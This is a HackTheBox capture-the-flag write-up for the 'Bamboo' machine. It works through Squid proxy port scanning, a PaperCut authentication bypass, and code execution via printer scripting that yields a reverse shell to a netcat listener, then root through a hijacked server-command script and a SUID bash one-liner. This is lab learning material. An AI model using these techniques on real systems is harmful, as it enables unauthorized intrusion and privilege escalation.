---
{"dg-publish":true,"permalink":"/ct-fs/htb/bamboo/","dgShowFileTree":true,"dg-note-properties":{}}
---

#linux #squid_server #proxy #papercut #PATH #web #webapp #pspy #RCE #auth_bypass #mysquidscanner #proxychains4 
## Recon
![Pasted image 20261207121920.png](/img/user/CTFs/HTB/Images/Bamboo%20Images/Pasted%20image%2020261207121920.png)

### Nmap:
```zsh
─$ nmap -p- -Pn -sC -sV $IP -oA ./nmap_full
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-07 15:19 -0500
Nmap scan report for 10.129.238.16
Host is up (0.087s latency).
Not shown: 65533 filtered tcp ports (no-response)
PORT     STATE SERVICE    VERSION
22/tcp   open  ssh        OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 83:b2:62:7d:9c:9c:1d:1c:43:8c:e3:e3:6a:49:f0:a7 (ECDSA)
|_  256 cf:48:f5:f0:a6:c1:f5:cb:f8:65:18:95:43:b4:e7:e4 (ED25519)
3128/tcp open  http-proxy Squid http proxy 5.9
|_http-server-header: squid/5.9
|_http-title: ERROR: The requested URL could not be retrieved
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 308.07 seconds
                                                              
```
initial portscanning shows open ports on 22 (SSH) and a Squid proxy on 3128.
### Port 3128 (Squid Proxy)
#### Manual Enumeration
![Pasted image 20261207122914.png](/img/user/CTFs/HTB/Images/Bamboo%20Images/Pasted%20image%2020261207122914.png)
Visiting it in the browser we see an error page for Squid version 5.9

```zsh
┌──(kali㉿kali)-[~/…/bamboo/exploit/foothold/mysquidscanner]
└─$ python3 mysquid.py --proxy 10.129.238.16:3128 --target 127.0.0.1 --allports

██╗  ██╗ █████╗  ██████╗██╗  ██╗██╗████████╗ █████╗ 
██║  ██║██╔══██╗██╔════╝██║ ██╔╝██║╚══██╔══╝██╔══██╗
███████║███████║██║     █████╔╝ ██║   ██║   ███████║
██╔══██║██╔══██║██║     ██╔═██╗ ██║   ██║   ██╔══██║
██║  ██║██║  ██║╚██████╗██║  ██╗██║   ██║   ██║  ██║
╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝╚═╝   ╚═╝   ╚═╝  ╚═╝
       S Q U I D   S C A N N E R   -   S S R F   E D I T I O N 

==================================================
[*] TARGET: 127.0.0.1
[*] Proxy: 10.129.238.16:3128 | Workers: 150 | Timeout: 2.0s | Retries: 2
==================================================

[+] PORT 22 OPEN -> SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.13
[+] PORT 3128 OPEN -> HTTP/1.1 400 Bad Request Server: squid/5.9 Mime-Version: 1.0 Date: Mon, 07 Dec 2026 21:08:33 GMT Content-Type: text/html;charset=utf-8 Content-Length: 3495 X-Squid-Error: ERR_INVALID_URL 0 Vary: Accept-Language Content-Language: en X-Cache: MISS from bamboo X-Cache-Lookup: NONE from bamboo:3128 Via: 1.1 bamboo (squid/5.9) Connection: close <!DOCTYPE html PUBLIC "-//W3C//DTD HTML 4.01//EN" "http://www.w3.org/TR/html4/strict.dtd"> <html><head> <meta type="copyright" content="Copyright (C) 1996-2020 The Squid Software Foundation and contributors"> <meta http-equiv="Content-Type" content="text/html; charset=utf-8"> <title>ERROR: The requested URL could not be retrieved</title> <style type="text/css"><!--   /*  * Copyright (C) 1996-2023 The Squid Software Foundation and contributors  *  * Squid software is distributed under GPLv2+ license and includes  * contributions from numerous individuals and organizations.  * Please see the COPYING and CONTRIBUTORS files for details.  */ /*  Stylesheet for Sq
[+] PORT 9173 OPEN -> HTTP/1.0 404 Not Found Content-Type: text/plain; charset=utf-8 X-Content-Type-Options: nosniff Date: Mon, 07 Dec 2026 21:08:43 GMT Content-Length: 19 404 page not found
[+] PORT 9174 OPEN -> HTTP/1.0 400 Bad Request Client sent an HTTP request to an HTTPS server.
[+] PORT 9193 OPEN -> Unknown Service
[+] PORT 9192 OPEN -> P
[+] PORT 9195 OPEN -> P
[+] PORT 9191 OPEN -> HTTP/1.1 302 Found Date: Mon, 07 Dec 2026 21:08:43 GMT Location: http://127.0.0.1/user
[+] PORT 32000 OPEN -> Unknown Service
[+] PORT 40702 OPEN -> GET / HTTP/1.0 Host: 127.0.0.1
[+] PORT 45938 OPEN -> GET / HTTP/1.0 Host: 127.0.0.1

==================================================
[*] FINAL RESULTS FOR 127.0.0.1
  [OPEN]    11 (Ports successfully reached)
  [BLOCKED] 0 (Denied by Squid policy, NOT closed)
  [CLOSED]  65524 (Refused by target)
  [TIMEOUT] 0 (Failed after 2 retries)

[*] OPEN PORTS: 22, 3128, 9173, 9174, 9191, 9192, 9193, 9195, 32000, 40702, 45938
[*] Results saved to: /home/kali/CTF/HTB/bamboo/exploit/foothold/mysquidscanner/Squid_Port.txt

```
I found a tool online for enumerating open ports through a squid proxy called [mysquidscanner](https://github.com/hack-ita/mysquidscanner). It can filter through the squid proxy and enumerate open ports similar to an SSRF vulnerability. As you can see we get several more open ports than we originally scanned.

```zsh
──(p3v)─(kali㉿kali)-[~/…/bamboo/exploit/foothold/CVE-2025-62168]
└─$ python3 cve-2025-62168.py --proxy http://bamboo.htb:3128
------------------------------------------------------------
 STEP 1 — Connecting to proxy...
------------------------------------------------------------
 Proxy: http://bamboo.htb:3128

------------------------------------------------------------
 STEP 2 — Sending request with injected token...
------------------------------------------------------------
 Injected Header: X-Test-Leak: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.ewo...

------------------------------------------------------------
 STEP 3 — Server responded, extracting error page...
------------------------------------------------------------

------------------------------------------------------------
 STEP 4 — Parsing mailto block from Squid error page...
------------------------------------------------------------
mailto:webmaster?subject=CacheErrorInfo%20-%20ERR_READ_ERROR&body=CacheHost%3A%20bamboo%0D%0AErrPage%3A%20ERR_READ_ERROR%0D%0AErr%3A%20%5Bnone%5D%0D%0ATimeStamp%3A%20Mon,%2007%20Dec%202026%2020%3A48%3A16%20GMT%0D%0A%0D%0AClientIP%3A%2010.10.14.109%0D%0A%0D%0AHTTP%20Request%3A%0D%0AGET%20%2F%20HTTP%2F1.1%0AUser-Agent%3A%20krakhen.dev-cve-2025-62168-poc%0D%0AX-Test-Leak%3A%20eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.ewogICJzdWIiOiAiMTIzNDU2Nzg5MCIsCiAgIm5hbWUiOiAia3Jha2hlbi5kZXYiLAogICJhZG1pbiI6IHRydWUsCiAgImlhdCI6IDE1MTYyMzkwMjIKfQo.LspWRdaIXcXllUuABCsYXRqBoKseG5vlb_YIW259aiU%0D%0AAccept%3A%20*%2F*%0D%0AAccept-Encoding%3A%20gzip,%20deflate,%20zstd%0D%0AHost%3A%20nonexistent.krakhen-test.local%0D%0A%0D%0A%0D%0A

------------------------------------------------------------
 STEP 5 — TOKEN LEAK CONFIRMED
------------------------------------------------------------
 eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.ewogICJzdWIiOiAiMTIzNDU2Nzg5MCIsCiAgIm5hbWUiOiAia3Jha2hlbi5kZXYiLAogICJhZG1pbiI6IHRydWUsCiAgImlhdCI6IDE1MTYyMzkwMjIKfQo.LspWRdaIXcXllUuABCsYXRqBoKseG5vlb_YIW259aiU

------------------------------------------------------------
 STEP 6 — Decoding JWT token...
------------------------------------------------------------
Header:
{
    "alg": "HS256",
    "typ": "JWT"
}

Payload:
{
    "sub": "1234567890",
    "name": "krakhen.dev",
    "admin": true,
    "iat": 1516239022
}

Signature:
LspWRdaIXcXllUuABCsYXRqBoKseG5vlb_YIW259aiU


------------------------------------------------------------
 DONE — PoC completed successfully.
------------------------------------------------------------

```
I also found a PoC that can leak JWTs for users on the system with this squid version. However when attempting to inject this as our token, it appears to be denied.

```zsh
┌──(kali㉿kali)-[~/…/bamboo/exploit/foothold/mysquidscanner]
└─$ curl -v -x http://bamboo.htb:3128 http://127.0.0.1:9191/user
*   Trying 10.129.238.16:3128...
* Host bamboo.htb:3128 was resolved.
* IPv6: (none)
* IPv4: 10.129.238.16
* Established connection to bamboo.htb (10.129.238.16 port 3128) from 10.10.14.109 port 35526 
* using HTTP/1.x
> GET http://127.0.0.1:9191/user HTTP/1.1
> Host: 127.0.0.1:9191
> User-Agent: curl/8.23.0
> Accept: */*
> Proxy-Connection: Keep-Alive
> 
* Request completely sent off
< HTTP/1.1 200 OK
< Date: Mon, 07 Dec 2026 22:00:21 GMT
< X-Frame-Options: SAMEORIGIN
< X-Content-Type-Options: nosniff
< X-XSS-Protection: 1
< Set-Cookie: JSESSIONID=node0xhitg55m9lif1dffkd29m77yy4.node0; Path=/; HttpOnly
< Expires: Thu, 01 Jan 1970 00:00:00 GMT
< Cache-Control: no-cache
< Cache-Control: no-store
< Pragma: no-cache
< Content-Type: text/html;charset=utf-8
< Vary: Accept-Encoding, User-Agent
< X-Cache: MISS from bamboo
< X-Cache-Lookup: MISS from bamboo:3128
< Transfer-Encoding: chunked
< Via: 1.1 bamboo (squid/5.9)
< Connection: keep-alive
< 
<!DOCTYPE HTML>
<!-- Application: app-server -->
<!-- Page: Home -->
<!-- Generated: Mon Dec 07 22:00:21 UTC 2026 -->
<html lang="en">
<head>
<meta http-equiv="Content-Type" content="text/html;charset=UTF-8"/>
<title>PaperCut Login for Trial License</title>
<link rel="shortcut icon" href="/images/icons3/favicon.ico" type="image/vnd.microsoft.icon"/>
<meta http-equiv="X-UA-Compatible" content="IE=Edge"/>
<meta name="description" content="PaperCut NG is a print management system. Log in to manage your print quotas, see your print history and configure your system."/>
<meta name="keywords" content="print quota, print control, print management, print accounting, software"/>
<meta name="viewport" content="width=device-width, initial-scale=0.8"/>
<link rel="stylesheet" type="text/css" href="/css/style.css?64379papercut" />
<link rel="stylesheet" type="text/css" href="/css/style-override.css?64379papercut" />
<link rel="stylesheet" type="text/css" href="/css/refresh.css?64379papercut" />
<!--[if IE 9]><link rel="stylesheet" type="text/css" href="/css/style-ie9.css?64379papercut" />
<![endif]-->
<!--[if IE 8]><link rel="stylesheet" type="text/css" href="/css/style-ie8.css?64379papercut" />
<![endif]-->
<!--[if IE 7]><link rel="stylesheet" type="text/css" href="/css/style-ie7.css?64379papercut" />
<![endif]-->
<!--[if IE 6]><link rel="stylesheet" type="text/css" href="/css/style-ie6.css?64379papercut" />

```
Manually enumerating the open ports we found with `mysquidscanner` we see that there was an entry on the server at `127.0.0.1:9191/user`. Curling through our proxy we find an endpoint for `papercut`.
## Initial Access
### CVE-2023-27351 (port 9191)

![Pasted image 20261207143000.png](/img/user/CTFs/HTB/Images/Bamboo%20Images/Pasted%20image%2020261207143000.png)
Setting up the proxy via `foxyproxy` in the browser we visit this endpoint and confirm the papercut server running version 22.0. This version is vulnerable to [CVE-2023-27351](https://www.sentinelone.com/blog/papercut-vulnerability/?utm_content=blog&utm_source=https%3A%2F%2Fwww.google.com%2F&utm_medium=organic-search) a CVSS 9.2 Authentication bypass vulnerability that abuses the setup function for the application. Additionally the version of papercut running also allows users to broadly inject scripts into printer devices on the server via the "scripting" section of each printer.

##### Authentication Bypass
```zsh
┌──(kali㉿kali)-[~/…/exploit/foothold/papercut/CVE-2023-27350-POC]
└─$ proxychains python3 vuln.py
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
  _____   _____   ___ __ ___ ____   ___ ____ _______  __  
 / __\ \ / / __|_|_  )  \_  )__ /__|_  )__  |__ / __|/  \ 
| (__ \ V /| _|___/ / () / / |_ \___/ /  / / |_ \__ \ () |
 \___| \_/ |___| /___\__/___|___/  /___|/_/ |___/___/\__/ 
                                                          


Enter the IP address: 127.0.0.14
[proxychains] Strict chain  ...  10.129.238.16:3128  ...  127.0.0.14:9191  ...  OK
Version: 22.0.6
HTTP Status Code: 200
1) Visit this URL > http://127.0.0.14:9191/app?service=page/SetupCompleted
2) Login Authentication Bypass > http://127.0.0.14:9191/app?service=page/Dashboard
                                                                                       
```
Running this PoC found on github I was able to reset the initial setup dialogue for this papercut instance by visiting the URL: `http://127.0.0.14:9191/app?service=page/SetupCompleted` which then forwards us to the second link in the PoC and gives us access to the admin dashboard.
##### Remote Code Execution
![Pasted image 20261207144407.png](/img/user/CTFs/HTB/Images/Bamboo%20Images/Pasted%20image%2020261207144407.png)
![Pasted image 20261207144151.png](/img/user/CTFs/HTB/Images/Bamboo%20Images/Pasted%20image%2020261207144151.png)
![Pasted image 20261207144310.png](/img/user/CTFs/HTB/Images/Bamboo%20Images/Pasted%20image%2020261207144310.png)
Online research has revealed that this server also allows custom scripting to be run via printer devices within papercut. By default the scripting engine was disabled so we had to go over to the Config Editor options tab and enable the `print-and-device.script.endabled` to a value of "Y". From there we navigate back to the template printer's page, click "scripting" and are greeted with an open script terminal.

![Pasted image 20261207151755.png](/img/user/CTFs/HTB/Images/Bamboo%20Images/Pasted%20image%2020261207151755.png)
![Pasted image 20261207153602.png](/img/user/CTFs/HTB/Images/Bamboo%20Images/Pasted%20image%2020261207153602.png)
We also had to disable the scripting sandbox setting so that the full java library is available for us to use. From there I did a sanity check script to see if it was actually reaching out to our machine with a curl to a `test.txt` file that we are serving via a simple python http server. Our test script was based on the [PoC](https://github.com/horizon3ai/CVE-2023-27350/tree/main) for this vulnerability on GitHub. 


```zsh
┌──(kali㉿kali)-[~/…/bamboo/exploit/foothold/papercut]
└─$ python3 -m http.server 8888
Serving HTTP on 0.0.0.0 port 8888 (http://0.0.0.0:8888/) ...
10.129.238.16 - - [07/Dec/2026 18:35:16] "GET /test.txt HTTP/1.1" 200 -

```
As suspected we confirm the script works. Now let's attempt to get a shell.


###### Reverse Shell
![Pasted image 20261207155456.png](/img/user/CTFs/HTB/Images/Bamboo%20Images/Pasted%20image%2020261207155456.png)
```zsh
┌──(kali㉿kali)-[~/…/bamboo/exploit/foothold/papercut]
└─$ nc -lnvp 8888
listening on [any] 8888 ...
connect to [10.10.14.109] from (UNKNOWN) [10.129.238.16] 44966
bash: cannot set terminal process group (663): Inappropriate ioctl for device
bash: no job control in this shell
papercut@bamboo:~/server$ 

```
After much trial and error with the [reverse shell generator](https://www.revshells.com/) online we finally get the system to execute our reverse shell and call back to our netcat listener as user `papercut`.

```zsh
papercut@bamboo:~/server$ cd
cd
papercut@bamboo:~$ ls -lash
ls -lash
total 324K
4.0K drwxr-xr-x  8 papercut papercut 4.0K Sep 30  2025 .
4.0K drwxr-xr-x  4 root     root     4.0K May 26  2023 ..
   0 lrwxrwxrwx  1 root     root        9 Sep 30  2025 .bash_history -> /dev/null
4.0K -rw-r--r--  1 papercut papercut  220 May 26  2023 .bash_logout
4.0K -rw-rw-r--  1 papercut papercut   74 May 26  2023 .bash_profile
4.0K -rw-r--r--  1 papercut papercut 3.7K May 26  2023 .bashrc
4.0K -rw-r--r--  1 papercut papercut  102 Sep 29  2022 .install-config
4.0K drwxrwxr-x  3 papercut papercut 4.0K May 26  2023 .local
4.0K -rw-r--r--  1 papercut papercut  881 May 26  2023 .profile
 52K -rwxr-xr-x  1 papercut papercut  50K Sep 29  2022 LICENCE.TXT
4.0K -rwxr-xr-x  1 papercut papercut 1.6K Sep 29  2022 README-LINUX.TXT
208K -rwxr-xr-x  1 papercut papercut 208K Sep 29  2022 THIRDPARTYLICENSEREADME.TXT
4.0K drwxr-xr-x  5 papercut papercut 4.0K May 26  2023 client
   0 lrwxrwxrwx  1 papercut papercut   24 May 26  2023 docs -> server/data/content/help
4.0K drwxr-xr-x  9 papercut papercut 4.0K May 26  2023 providers
4.0K drwxr-xr-x  6 papercut papercut 4.0K May 26  2023 release
4.0K drwxr-xr-x  5 papercut papercut 4.0K May 26  2023 runtime
4.0K drwxr-xr-x 13 papercut papercut 4.0K May 26  2023 server
4.0K -rwxr-xr-x  1 papercut papercut 3.1K Sep 29  2022 uninstall
4.0K -rw-r-----  1 root     papercut   33 Dec  7 20:18 user.txt

```
We move over to our current user's home folder and find user.txt sitting there waiting for us.

## Privilege Escalation
### PATH Vulnerability

```zsh
papercut@bamboo:~$ echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin:/home/papercut/server/bin/linux-x64
```
First thing we do to establish a more stable connection is setup ssh keys in `papercut's` home folder. From there we begin our base privesc enumeration and come across some interesting tells inside the `$PATH` variable. It would appear that we have write access over the `/home/papercut/server/bin/linux-x64` directory. If this directory is used by a `root` owned process we might be able to make the system execute malicious commands as `root`. 

```zsh
apercut@bamboo:~$ ls /home/papercut/server/bin/linux-x64/
total 13M
4.0K drwxr-xr-x 3 papercut papercut 4.0K May 26  2023 .
4.0K drwx------ 3 papercut papercut 4.0K Sep 29  2022 ..
4.0K -rw-r--r-- 1 papercut papercut 1.5K Sep 29  2022 .common
112K -rwxr-xr-x 1 papercut papercut 109K Sep 29  2022 app-monitor
8.0K -rw-r--r-- 1 papercut papercut 5.4K Sep 29  2022 app-monitor.conf
 20K -rwxr-xr-x 1 papercut papercut  17K Sep 29  2022 app-server
 12K -r-s--x--x 1 root     root      11K Sep 29  2022 authpam
4.0K -rwxr-xr-x 1 papercut papercut 2.4K Sep 29  2022 authsamba
4.0K -rwxr-xr-x 1 papercut papercut  479 Sep 29  2022 create-client-config-file
4.0K -rwxr-xr-x 1 papercut papercut  468 Sep 29  2022 create-ssl-keystore
4.0K -rwxr-xr-x 1 papercut papercut  763 Sep 29  2022 db-tools
4.0K -rwxr-xr-x 1 papercut papercut  501 Sep 29  2022 direct-print-monitor-config-initializer
4.0K -rwxr-xr-x 1 papercut papercut 2.3K Sep 29  2022 gather-ldap-settings
4.0K drwxr-xr-x 2 papercut papercut 4.0K May 26  2023 lib
484K -rwxr-xr-x 1 papercut papercut 482K Sep 29  2022 pc-pdl-to-image
 13M -rwxr-xr-x 1 papercut papercut  13M Sep 29  2022 pc-split-scan
 12K -rwxr-xr-x 1 papercut papercut 9.4K Sep 29  2022 pc-udp-redirect
8.0K -rwxr-xr-x 1 papercut papercut 7.4K Sep 29  2022 roottasks
8.0K -rwxr-xr-x 1 papercut papercut 7.6K Sep 29  2022 sambauserdir
4.0K -rwxr-xr-x 1 papercut papercut  493 Sep 29  2022 server-command
4.0K -rwxr-xr-x 1 papercut papercut 2.3K Sep 29  2022 setperms
4.0K -rwxr-xr-x 1 papercut papercut  286 Sep 29  2022 start-server
 12K -rwxr-xr-x 1 papercut papercut  11K Sep 29  2022 stduserdir
4.0K -rwxr-xr-x 1 papercut papercut  279 Sep 29  2022 stop-server
4.0K -rwxr-xr-x 1 papercut papercut  480 Sep 29  2022 upgrade-server-configuration

```
As a sanity check we do confirm that our user has write access over this directory. Since this has implications about the `papercut` server let's see if interacting with the application again will force some of these commands to be run in a root context. 

![Pasted image 20261208141431.png](/img/user/CTFs/HTB/Images/Bamboo%20Images/Pasted%20image%2020261208141431.png)
![Pasted image 20261208142348.png](/img/user/CTFs/HTB/Images/Bamboo%20Images/Pasted%20image%2020261208142348.png)
```zsh
2026/12/08 22:13:24 CMD: UID=0     PID=126063 | bash -c "/home/papercut/server/bin/linux-x64/server-command" get-config health.api.key 
2026/12/08 22:13:24 CMD: UID=0     PID=126064 | /bin/sh /home/papercut/server/bin/linux-x64/server-command get-config health.api.key 
2026/12/08 22:13:24 CMD: UID=0     PID=126065 | /bin/sh /home/papercut/server/bin/linux-x64/server-command get-config health.api.key 
2026/12/08 22:13:24 CMD: UID=0     PID=126066 | /bin/sh /home/papercut/server/bin/linux-x64/server-command get-config health.api.key 
2026/12/08 22:13:24 CMD: UID=0     PID=126067 | ???
2026/12/08 22:13:24 CMD: UID=0     PID=126073 | /bin/sh /home/papercut/server/bin/linux-x64/server-command get-config health.api.key 
2026/12/08 22:13:24 CMD: UID=0     PID=126072 | /bin/sh /home/papercut/server/bin/linux-x64/server-command get-config health.api.key 
2026/12/08 22:13:24 CMD: UID=0     PID=126071 | /bin/sh /home/papercut/server/bin/linux-x64/server-command get-config health.api.key 
2026/12/08 22:13:24 CMD: UID=0     PID=126074 | /bin/sh /home/papercut/server/bin/linux-x64/server-command get-config health.api.key 
```
After some digging and admittedly needing to check a walkthrough we find that clicking through "Enable Printing" --> "Print Queues" --> "Import BYOD-friendly print queues" --> "Next" --> "Start Importing Mobility Print printers" with `pspy` running on the server we see that that workflow triggers `/home/papercut/server/bin/linux-x64/server-command`. Let's write a malicious bash one liner into the binary to get a root shell.

```zsh
papercut@bamboo:~/server/bin/linux-x64$ echo 'cp /bin/bash /tmp/bash && chmod +s /tmp/bash' > server-command 
```

![Pasted image 20261208142845.png](/img/user/CTFs/HTB/Images/Bamboo%20Images/Pasted%20image%2020261208142845.png)

```zsh
2026/12/08 22:28:11 CMD: UID=0     PID=128472 | bash -c "/home/papercut/server/bin/linux-x64/server-command" get-config health.api.key 
2026/12/08 22:28:11 CMD: UID=0     PID=128473 | bash -c "/home/papercut/server/bin/linux-x64/server-command" get-config health.api.key 
```

```zsh
papercut@bamboo:~/server/bin/linux-x64$ ls /tmp
total 1.4M
4.0K drwxrwxrwt 15 root     root     4.0K Dec  8 22:28 .
4.0K drwxr-xr-x 19 root     root     4.0K Sep 30  2025 ..
4.0K drwxrwxrwt  2 root     root     4.0K Dec  8 20:44 .ICE-unix
4.0K drwxrwxrwt  2 root     root     4.0K Dec  8 20:44 .Test-unix
4.0K drwxrwxrwt  2 root     root     4.0K Dec  8 20:44 .X11-unix
4.0K drwxrwxrwt  2 root     root     4.0K Dec  8 20:44 .XIM-unix
4.0K drwxrwxrwt  2 root     root     4.0K Dec  8 20:44 .font-unix
1.4M -rwsr-sr-x  1 root     root     1.4M Dec  8 22:28 bash

papercut@bamboo:~/server/bin/linux-x64$ /tmp/bash -p
bash-5.1# whoami
root
bash-5.1# ls /root
output	root.txt  snap
```
We write up a quick oneliner to copy `/bin/bash` into `/tmp/bash` and add a SUID permission bit so that we can retain the owners permissions when executing (`root` in our context). We hit "Refresh Servers", confirming the command is called again in `pspy`, and confirm that our malicious `/tmp/bash` is created and is SUID enabled. Successfully got a root shell and find `root.txt` in `/root`. Pwned.

## Final Thoughts
>[!Takeaways]
>- Always try and get a more stable session (ssh, official logins, etc.) when compromising. The data you receive from enumerating may actually be different than in your reverse shell context. (i.e. PATH variable was more verbose in this case).
>- When trying to validate backend tasks/commands see if it makes sense to run pspy while poking around to see if you can confirm those processes and commands
>- If you run into a proxy server add it to proxychains and then re-enumerate open services. Foxyproxy for browsing. Also squidscanner for Squid servers specifically
>- Learn more about verbose errors and what that tells us from an attack perspective.
>- Try harder...



